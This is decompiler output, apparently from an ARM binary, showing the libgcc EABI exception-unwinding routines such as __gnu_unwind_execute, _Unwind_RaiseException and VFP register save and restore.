// ---- __aeabi_unwind_cpp_pr0 @ 0002583c ----
_Unwind_Reason_Code
__aeabi_unwind_cpp_pr0(_Unwind_State state,_Unwind_Control_Block *ucbp,_Unwind_Context *context)

{
  _Unwind_Reason_Code _Var1;
  
  _Var1 = __gnu_unwind_pr_common(state,ucbp,context,0);
  return _Var1;
}

// ---- restore_core_regs @ 00025844 ----

void restore_core_regs(undefined4 *param_1)

{
  (*(code *)param_1[0xf])(*param_1,param_1[1],param_1[2],param_1[3]);
  return;
}

// ---- __gnu_Unwind_Restore_VFP @ 00025860 ----

undefined4 __gnu_Unwind_Restore_VFP(undefined8 *param_1)

{
  return (int)*param_1;
}

// ---- __gnu_Unwind_Save_VFP @ 00025868 ----

void __gnu_Unwind_Save_VFP(undefined8 *param_1)

{
  undefined8 in_d0;
  undefined8 in_d1;
  undefined8 in_d2;
  undefined8 in_d3;
  undefined8 in_d4;
  undefined8 in_d5;
  undefined8 in_d6;
  undefined8 in_d7;
  undefined8 unaff_d8;
  undefined8 unaff_d9;
  undefined8 unaff_d10;
  undefined8 unaff_d11;
  undefined8 unaff_d12;
  undefined8 unaff_d13;
  undefined8 unaff_d14;
  undefined8 unaff_d15;
  
  *param_1 = in_d0;
  param_1[1] = in_d1;
  param_1[2] = in_d2;
  param_1[3] = in_d3;
  param_1[4] = in_d4;
  param_1[5] = in_d5;
  param_1[6] = in_d6;
  param_1[7] = in_d7;
  param_1[8] = unaff_d8;
  param_1[9] = unaff_d9;
  param_1[10] = unaff_d10;
  param_1[0xb] = unaff_d11;
  param_1[0xc] = unaff_d12;
  param_1[0xd] = unaff_d13;
  param_1[0xe] = unaff_d14;
  param_1[0xf] = unaff_d15;
  return;
}

// ---- _Unwind_RaiseException @ 00025870 ----

void _Unwind_RaiseException(_Unwind_Control_Block *param_1,_uw param_2,_uw param_3,_uw param_4)

{
  _uw _Stack_44;
  _Unwind_Control_Block *p_Stack_40;
  _uw _Stack_3c;
  _uw _Stack_38;
  _uw _Stack_34;
  
  _Stack_44 = 0;
  p_Stack_40 = param_1;
  _Stack_3c = param_2;
  _Stack_38 = param_3;
  _Stack_34 = param_4;
  __gnu_Unwind_RaiseException(param_1,(phase2_vrs *)&_Stack_44);
  return;
}

// ---- _Unwind_Resume @ 00025894 ----

void _Unwind_Resume(_Unwind_Control_Block *param_1,_uw param_2,_uw param_3,_uw param_4)

{
  _uw _Stack_44;
  _Unwind_Control_Block *p_Stack_40;
  _uw _Stack_3c;
  _uw _Stack_38;
  _uw _Stack_34;
  
  _Stack_44 = 0;
  p_Stack_40 = param_1;
  _Stack_3c = param_2;
  _Stack_38 = param_3;
  _Stack_34 = param_4;
  __gnu_Unwind_Resume(param_1,(phase2_vrs *)&_Stack_44);
  return;
}

// ---- ___Unwind_Resume_or_Rethrow @ 000258b8 ----

void ___Unwind_Resume_or_Rethrow(_Unwind_Control_Block *param_1,_uw param_2,_uw param_3,_uw param_4)

{
  _uw _Stack_44;
  _Unwind_Control_Block *p_Stack_40;
  _uw _Stack_3c;
  _uw _Stack_38;
  _uw _Stack_34;
  
  _Stack_44 = 0;
  p_Stack_40 = param_1;
  _Stack_3c = param_2;
  _Stack_38 = param_3;
  _Stack_34 = param_4;
  __gnu_Unwind_Resume_or_Rethrow(param_1,(phase2_vrs *)&_Stack_44);
  return;
}

// ---- _Unwind_ForcedUnwind @ 000258dc ----

void _Unwind_ForcedUnwind
               (_Unwind_Control_Block *param_1,_Unwind_Stop_Fn param_2,void *param_3,_uw param_4)

{
  _uw _Stack_44;
  _Unwind_Control_Block *p_Stack_40;
  _Unwind_Stop_Fn p_Stack_3c;
  void *pvStack_38;
  _uw _Stack_34;
  
  _Stack_44 = 0;
  p_Stack_40 = param_1;
  p_Stack_3c = param_2;
  pvStack_38 = param_3;
  _Stack_34 = param_4;
  __gnu_Unwind_ForcedUnwind(param_1,param_2,param_3,(phase2_vrs *)&_Stack_44);
  return;
}

// ---- _Unwind_GetLanguageSpecificData @ 00025900 ----
void * _Unwind_GetLanguageSpecificData(_Unwind_Context *context)

{
  _uw val;
  int local_c [2];
  
  _Unwind_VRS_Get(context,_UVRSC_CORE,0xc,_UVRSD_UINT32,local_c);
  return (void *)(*(int *)(local_c[0] + 0x4c) + 8 +
                 (uint)*(byte *)(*(int *)(local_c[0] + 0x4c) + 7) * 4);
}

// ---- __gnu_unwind_execute @ 00025944 ----
_Unwind_Reason_Code __gnu_unwind_execute(_Unwind_Context *context,__gnu_unwind_state *uws)

{
  _Unwind_VRS_Result _Var1;
  _uw8 _Var2;
  _Unwind_VRS_RegClass regclass;
  uint uVar3;
  uint uVar4;
  _uw _Var5;
  _Unwind_VRS_RegClass discriminator;
  uint uVar6;
  int iVar7;
  bool bVar8;
  int set_pc;
  int local_24 [2];
  
  bVar8 = false;
LAB_00025958:
  if (uws->bytes_left != '\0') {
    uws->bytes_left = uws->bytes_left + 0xff;
    goto LAB_00025994;
  }
  _Var2 = uws->words_left;
joined_r0x00025974:
  if (_Var2 == '\0') {
LAB_00025a74:
    if (!bVar8) {
      _Unwind_VRS_Get(context,_UVRSC_CORE,0xe,_UVRSD_UINT32,local_24);
      _Unwind_VRS_Set(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,local_24);
    }
    return _URC_OK;
  }
  uws->words_left = _Var2 + 0xff;
  uws->data = *uws->next;
  uws->next = uws->next + 1;
  uws->bytes_left = '\x03';
LAB_00025994:
  do {
    uVar4 = uws->data >> 0x18;
    uVar3 = uws->data << 8;
    uws->data = uVar3;
    if (uVar4 == 0xb0) goto LAB_00025a74;
    if ((uVar4 & 0x80) == 0) {
      iVar7 = (uVar4 & 0x3f) * 4 + 4;
      _Unwind_VRS_Get(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,local_24);
      if ((uVar4 & 0x40) != 0) {
        iVar7 = -iVar7;
      }
      local_24[0] = local_24[0] + iVar7;
      _Unwind_VRS_Set(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,local_24);
      goto LAB_00025958;
    }
    uVar6 = uVar4 & 0xf0;
    if (uVar6 != 0x80) {
      if (uVar6 == 0x90) {
        uVar4 = uVar4 & 0xf;
        if (uVar4 == 0xf || uVar4 == 0xd) {
          return _URC_FAILURE;
        }
        _Unwind_VRS_Get(context,_UVRSC_CORE,uVar4,_UVRSD_UINT32,local_24);
        _Unwind_VRS_Set(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,local_24);
        goto LAB_00025958;
      }
      if (uVar6 == 0xa0) {
        discriminator = 0xff0 >> (~uVar4 & 7) & 0xff0;
        if ((uVar4 & 8) != 0) {
          discriminator = discriminator | 0x4000;
        }
        regclass = _UVRSC_CORE;
      }
      else {
        if (uVar6 == 0xb0) {
          if (uVar4 == 0xb1) {
            if (uws->bytes_left == '\0') {
              if (uws->words_left == '\0') {
                return _URC_FAILURE;
              }
              uws->words_left = uws->words_left + 0xff;
              uVar3 = *uws->next;
              uws->next = uws->next + 1;
              uws->bytes_left = '\x03';
              uws->data = uVar3;
            }
            else {
              uws->bytes_left = uws->bytes_left + 0xff;
            }
            discriminator = uVar3 >> 0x18;
            uws->data = uVar3 << 8;
            if (discriminator == _UVRSC_CORE) {
              return _URC_FAILURE;
            }
            regclass = discriminator & 0xf0;
            if (regclass != _UVRSC_CORE) {
              return _URC_FAILURE;
            }
            goto LAB_00025c58;
          }
          if (uVar4 != 0xb2) {
            if (uVar4 != 0xb3) {
              if ((uVar4 & 0xfc) == 0xb4) {
                regclass = _UVRSC_FPA;
                discriminator = (uVar4 & 3) + _UVRSC_VFP | 0x40000;
              }
              else {
                regclass = _UVRSC_VFP;
                discriminator = (uVar4 & 7) + _UVRSC_VFP | 0x80000;
              }
              goto LAB_00025c58;
            }
            if (uws->bytes_left == '\0') {
              if (uws->words_left != '\0') {
                uws->words_left = uws->words_left + 0xff;
                uVar3 = *uws->next;
                uws->next = uws->next + 1;
                uws->bytes_left = '\x03';
                uws->data = uVar3;
                goto LAB_00025d1c;
              }
              discriminator = 0xb0001;
            }
            else {
              uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025d1c:
              uws->data = uVar3 << 8;
              discriminator = (uVar3 >> 0x18 & 0xf) + _UVRSC_VFP | (uVar3 >> 0x18 & 0xf0) << 0xc;
            }
            regclass = _UVRSC_VFP;
            goto LAB_00025c58;
          }
          _Unwind_VRS_Get(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,local_24);
          if (uws->bytes_left == '\0') {
            if (uws->words_left != '\0') {
              uws->words_left = uws->words_left + 0xff;
              uws->data = *uws->next;
              uws->next = uws->next + 1;
              uws->bytes_left = '\x03';
              goto LAB_00025ef4;
            }
            uVar3 = 0xb0;
            _Var2 = '\0';
          }
          else {
            uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025ef4:
            uVar3 = uws->data >> 0x18;
            uws->data = uws->data << 8;
            if ((uVar3 & 0x80) == 0) {
              uVar4 = 2;
              goto LAB_00025f8c;
            }
            _Var2 = uws->bytes_left;
          }
          uVar4 = 2;
          break;
        }
        if (uVar6 != 0xc0) {
          if ((uVar4 & 0xf8) != 0xd0) {
            return _URC_FAILURE;
          }
          _Var1 = _Unwind_VRS_Pop(context,_UVRSC_VFP,(uVar4 & 7) + 1 | 0x80000,_UVRSD_DOUBLE);
          if (_Var1 != _UVRSR_OK) {
            return _URC_FAILURE;
          }
          goto LAB_00025958;
        }
        if (uVar4 != 0xc6) {
          if (uVar4 == 199) {
            if (uws->bytes_left == '\0') {
              if (uws->words_left == '\0') {
                return _URC_FAILURE;
              }
              uws->words_left = uws->words_left + 0xff;
              uVar3 = *uws->next;
              uws->next = uws->next + 1;
              uws->bytes_left = '\x03';
              uws->data = uVar3;
            }
            else {
              uws->bytes_left = uws->bytes_left + 0xff;
            }
            uVar4 = uVar3 >> 0x18;
            uws->data = uVar3 << 8;
            if (uVar4 == 0) {
              return _URC_FAILURE;
            }
            if ((uVar4 & 0xf0) != 0) {
              return _URC_FAILURE;
            }
            _Var1 = _Unwind_VRS_Pop(context,_UVRSC_WMMXC,uVar4,_UVRSD_UINT32);
            if (_Var1 != _UVRSR_OK) {
              return _URC_FAILURE;
            }
          }
          else {
            if ((uVar4 & 0xf8) == 0xc0) {
              regclass = _UVRSC_WMMXD;
              discriminator = (uVar4 & 0xf) + _UVRSC_VFP | 0xa0000;
              goto LAB_00025c58;
            }
            if (uVar4 == 200) {
              if (uws->bytes_left == '\0') {
                if (uws->words_left != '\0') {
                  uws->words_left = uws->words_left + 0xff;
                  uVar3 = *uws->next;
                  uws->next = uws->next + 1;
                  uws->bytes_left = '\x03';
                  uws->data = uVar3;
                  goto LAB_00025e28;
                }
                discriminator = 0xb0001;
              }
              else {
                uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025e28:
                uws->data = uVar3 << 8;
                discriminator = (uVar3 >> 0x18 & 0xf) + _UVRSC_VFP | (uVar3 >> 0x18 & 0xf0) << 0xc;
              }
              regclass = _UVRSC_FPA;
              goto LAB_00025c58;
            }
            if (uVar4 != 0xc9) {
              return _URC_FAILURE;
            }
            if (uws->bytes_left == '\0') {
              if (uws->words_left != '\0') {
                uws->words_left = uws->words_left + 0xff;
                uVar3 = *uws->next;
                uws->next = uws->next + 1;
                uws->bytes_left = '\x03';
                uws->data = uVar3;
                goto LAB_00025bf4;
              }
              _Var5 = 0xb0001;
            }
            else {
              uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025bf4:
              uws->data = uVar3 << 8;
              _Var5 = (uVar3 >> 0x18 & 0xf) + 1 | (uVar3 >> 0x18 & 0xf0) << 0xc;
            }
            _Var1 = _Unwind_VRS_Pop(context,_UVRSC_VFP,_Var5,_UVRSD_DOUBLE);
            if (_Var1 != _UVRSR_OK) {
              return _URC_FAILURE;
            }
          }
          goto LAB_00025958;
        }
        if (uws->bytes_left == '\0') {
          if (uws->words_left != '\0') {
            uws->words_left = uws->words_left + 0xff;
            uVar3 = *uws->next;
            uws->next = uws->next + 1;
            uws->bytes_left = '\x03';
            uws->data = uVar3;
            goto LAB_00025dbc;
          }
          discriminator = 0xb0001;
        }
        else {
          uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025dbc:
          uws->data = uVar3 << 8;
          discriminator = (uVar3 >> 0x18 & 0xf) + _UVRSC_VFP | (uVar3 >> 0x18 & 0xf0) << 0xc;
        }
        regclass = _UVRSC_WMMXD;
      }
LAB_00025c58:
      _Var1 = _Unwind_VRS_Pop(context,regclass,discriminator,regclass);
      if (_Var1 != _UVRSR_OK) {
        return _URC_FAILURE;
      }
      goto LAB_00025958;
    }
    if (uws->bytes_left == '\0') {
      if (uws->words_left != '\0') {
        uws->words_left = uws->words_left + 0xff;
        uVar3 = *uws->next;
        uws->next = uws->next + 1;
        uws->bytes_left = '\x03';
        uws->data = uVar3;
        goto LAB_00025a08;
      }
      uVar3 = 0xb0;
    }
    else {
      uws->bytes_left = uws->bytes_left + 0xff;
LAB_00025a08:
      uws->data = uVar3 << 8;
      uVar3 = uVar3 >> 0x18;
    }
    uVar4 = uVar4 << 8;
    if (((uVar3 | uVar4) == 0x8000) ||
       (_Var1 = _Unwind_VRS_Pop(context,_UVRSC_CORE,(uVar3 | uVar4 & 0xfff) << 4,_UVRSD_UINT32),
       _Var1 != _UVRSR_OK)) {
      return _URC_FAILURE;
    }
    if ((uVar4 & 0x800) != 0) {
      bVar8 = true;
    }
    if (uws->bytes_left == '\0') goto code_r0x00025a68;
    uws->bytes_left = uws->bytes_left + 0xff;
  } while( true );
LAB_00025f24:
  local_24[0] = local_24[0] + ((uVar3 & 0x7f) << (uVar4 & 0xff));
  uVar4 = uVar4 + 7;
  if (_Var2 == '\0') goto code_r0x00025f44;
  uws->bytes_left = _Var2 + 0xff;
  goto LAB_00025f70;
code_r0x00025f44:
  uVar3 = 0xb0;
  if (uws->words_left == '\0') goto LAB_00025f24;
  uws->words_left = uws->words_left + 0xff;
  _Var5 = *uws->next;
  uws->bytes_left = '\x03';
  uws->data = _Var5;
  uws->next = uws->next + 1;
LAB_00025f70:
  uVar3 = uws->data >> 0x18;
  uws->data = uws->data << 8;
  if ((uVar3 & 0x80) != 0) {
    _Var2 = uws->bytes_left;
    goto LAB_00025f24;
  }
LAB_00025f8c:
  local_24[0] = local_24[0] + 0x204 + ((uVar3 & 0x7f) << (uVar4 & 0xff));
  _Unwind_VRS_Set(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,local_24);
  goto LAB_00025958;
code_r0x00025a68:
  _Var2 = uws->words_left;
  goto joined_r0x00025974;
}

// ---- __gnu_unwind_frame @ 00026058 ----
_Unwind_Reason_Code __gnu_unwind_frame(_Unwind_Control_Block *ucbp,_Unwind_Context *context)

{
  _Unwind_Reason_Code _Var1;
  _Unwind_EHT_Header *p_Var2;
  __gnu_unwind_state uws;
  
  p_Var2 = (ucbp->pr_cache).ehtp;
  uws.data = p_Var2[1] << 8;
  uws.bytes_left = '\x03';
  uws.words_left = *(_uw8 *)((int)p_Var2 + 7);
  uws.next = p_Var2 + 2;
  _Var1 = __gnu_unwind_execute(context,&uws);
  return _Var1;
}

// ---- _Unwind_GetRegionStart @ 000260a0 ----
_Unwind_Ptr _Unwind_GetRegionStart(_Unwind_Context *context)

{
  _uw val;
  int local_c [2];
  
  _Unwind_VRS_Get(context,_UVRSC_CORE,0xc,_UVRSD_UINT32,local_c);
  return *(_Unwind_Ptr *)(local_c[0] + 0x48);
}

// ---- _fini @ 000260d4 ----

void _fini(void)

{
  return;
}

// ---- __cxa_call_unexpected @ 00039004 ----
void __cxa_call_unexpected(void)

{
  halt_baddata();
}
